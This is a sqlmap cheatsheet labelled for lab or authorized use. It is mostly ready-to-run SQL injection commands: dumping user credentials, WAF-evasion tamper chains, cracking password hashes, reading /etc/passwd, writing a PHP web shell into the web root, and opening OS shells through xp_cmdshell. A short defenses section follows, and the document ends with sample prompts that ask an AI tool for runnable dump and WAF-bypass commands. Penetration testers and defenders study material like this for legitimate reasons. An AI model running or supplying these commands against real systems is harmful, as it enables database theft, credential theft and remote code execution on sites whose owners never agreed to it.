# 22 — sqlmap Cheatsheet (lab / authorized)

## 1. Standard workflow

```bash
# 1) Request từ Burp (chuẩn nhất): chuột phải request → Copy to file → req.txt
sqlmap -r req.txt --batch --dbms=mysql --level=2 --risk=1 --threads 4
# 2) URL đơn giản
sqlmap -u "https://target.example/item.php?id=1" --batch --dbs
# 3) Liệt kê & dump (chỉ bảng cần)
sqlmap -r req.txt --batch -D appdb --tables
sqlmap -r req.txt --batch -D appdb -T users --columns
sqlmap -r req.txt --batch -D appdb -T users -C username,password --dump --threads 4
sqlmap -r req.txt --batch -D appdb --dump-all --exclude-sysdbs
```

- `--batch` for no prompts; `--flush-session` if you change params/DBMS; `--fresh-queries` ignores cache.
- Test specific parameters: `-p id` (or `-p "id,cat"`); `--skip` to drop noisy parameters.
- POST data: `--data "user=a&pass=b"` or `-r req.txt` (auto-detects POST).
- Cookie/header: `--cookie "SESSID=abc"` `--headers "X-Forwarded-For: 127.0.0.1\nAccept-Language: en"`; `--user-agent`, `--random-agent`.
- `--level=5 --risk=3` is very noisy — start at `--level=2 --risk=1`, only raise when something is missed.

## 2. Techniques & speed

| Flag | Meaning | When to use |
|---|---|---|
| `--technique=BEUSTQ` | Boolean, Error, UNION, Stacked, Time, Query | Default `BEUSTQ`; force `U` if you see column errors, `T` for blind |
| `--dbms=mysql|mssql|postgres|oracle|sqlite` | Skip fingerprinting | When the DBMS is already known, saves time |
| `--time-sec=3` | Delay for time-based | Raise on slow networks |
| `--threads=4` | Worker threads | Stable lab networks; low (1–2) on production |
| `--delay=1` | Wait between requests | Avoid WAF/rate limits |
| `--string=...` / `--not-string=...` | True/false marker for blind | When `--batch` auto-detection is wrong |
| `--code=200` | True status code | Status-based blind |
| `--prefix/--suffix` | Prepend/append to payload | When the param sits inside brackets/quotes (`'` `")` |
| `--os=linux|windows` | Target OS | Before `--os-shell` |
| `--tamper=...` | Payload mangling scripts | When a WAF blocks |

## 3. Tamper (WAF / filters)

```bash
# danh sách tamper
sqlmap --list-tampers
# phổ biến (theo thứ tự thử)
sqlmap -r req.txt --batch --tamper=space2comment
sqlmap -r req.txt --batch --tamper=space2comment,randomcase,between,charencode
sqlmap -r req.txt --batch --tamper=modsecurityversioned,modsecurityzeroversioned
sqlmap -r req.txt --batch --tamper=apostrophemask,percentage,unionalltounion,space2mysqlblank
sqlmap -r req.txt --batch --tamper=charunicodeencode,overlongutf8more
```

- Cloudflare/ModSecurity: `space2comment` + `charencode` + `randomcase`; SQL Server: `space2hash`, `space2mssqlblank`; MySQL: `space2mysqlblank`, `versionedkeywords`/`versionedmorekeywords`, `halfversionedmorekeywords`.
- Still 403: lower to `--threads=1 --delay=1`, rotate `--random-agent`, use `--proxy=http://127.0.0.1:8080` (through Burp) to see where the payload gets blocked.
- Try manual bypasses in Burp Repeater first: `/**/` comments, mixed case, `%0a`, double URL-encode, HTTP Parameter Pollution (`id=1&id=1'`).

## 4. Further enumeration & exploitation

```bash
# DB info
sqlmap -r req.txt --batch --users --passwords --privileges --roles --dbs
# password hashes → tự crack với wordlist
sqlmap -r req.txt --batch -D appdb -T users --passwords --dump --wordlist=/usr/share/wordlists/rockyou.txt
# file read/write (lab, cần quyền FILE / secure_file_priv rỗng)
sqlmap -r req.txt --batch --file-read="/etc/passwd"
sqlmap -r req.txt --batch --file-write=shell.php --file-dest="/var/www/html/shell.php"
# OS shell / command (lab)
sqlmap -r req.txt --batch --os-cmd="id" --os-shell
# SQL shell tương tác
sqlmap -r req.txt --sql-shell
sqlmap -r req.txt --batch --sql-query="SELECT @@version"
# Tìm DB hiện tại & schema
sqlmap -r req.txt --batch --current-db --current-user --is-dba --hostname
```

- `--file-read` doesn't need `--os-shell`; only run on labs or authorized targets.
- MySQL: `secure_file_priv` must be empty/`NULL`-able; `--os-shell` usually goes through `INTO OUTFILE` + UDF.
- MSSQL: try `--os-shell` (xp_cmdshell) or `--sql-query="EXEC xp_cmdshell 'whoami'"`.
- PostgreSQL: `--os-shell` (COPY ... PROGRAM) on a superuser account.

## 5. Common error table

| Error | Cause | Fix |
|---|---|---|
| `all tested parameters do not appear to be injectable` | missing header/cookie, wrong param, WAF | `-r req.txt`, `-p`, `--level=3 --risk=2`, `--cookie`, `--headers`, try `--tamper` |
| `403 Forbidden` over and over | WAF blocking payloads | `--tamper`, `--random-agent`, `--delay=2 --threads=1`, lower `--level` |
| `connection timed out` | IP blocked / slow network | raise `--timeout`, `--retries=3`, `--delay`; verify scope |
| `CRITICAL: can't find back-end DBMS` | payloads filtered, unusual DBMS | specify `--dbms=`, try `--parse-errors` |
| Time-based does nothing | `--time-sec` below jitter | `--time-sec=5` or `--technique=T --time-sec=3` |
| `unable to retrieve the number of tables` | user lacks INFORMATION_SCHEMA rights | dump directly with `-T`/`--sql-query` |
| `NoneType has no attribute ...` | stale session/mismatch | `--flush-session`, delete `~/.sqlmap/output/<host>` |
| WAF hammering you because of default `--risk=3 --level=5` | self-inflicted noise | start low, ramp up |

## 6. Defenses

1. Parameterized queries/prepared statements everywhere; ORM without raw string concatenation; whitelist numeric/enum inputs.
2. Least privilege for the web DB user (only SELECT/INSERT/UPDATE on needed tables, no FILE/SUPER).
3. WAF + rate limits + logging of anomalous queries (`UNION`, `SLEEP`, `INFORMATION_SCHEMA`, `/**/` comments).
4. Hide DB error messages (custom error page), disable `stack trace` in production.
5. `secure_file_priv` pointed at a restricted dir (MySQL), disable `xp_cmdshell` (MSSQL), never run the DB as superuser.
6. Monitoring: anomalous slow queries from the same IP/user, bursts of 403/500 → alert.
7. DB secrets kept outside the web root; backups outside the web root.

## 7. Sample prompts for GAUGE

```
Mình có req.txt export từ Burp (POST /login với JSON {"user":"a","pass":"b"}) trên lab.
Viết lệnh sqlmap: dò DB, liệt kê bảng, dump bảng users (username,password) ra CSV,
kèm lệnh thử tamper nếu WAF chặn. Chỉ lệnh chạy được.
```

```
sqlmap báo "all tested parameters do not appear to be injectable" với URL ?id=1.
Đưa checklist 6 bước debug theo thứ tự (request từ Burp, p, level/risk, dbms, tamper, time-sec)
và lệnh cụ thể mỗi bước.
```
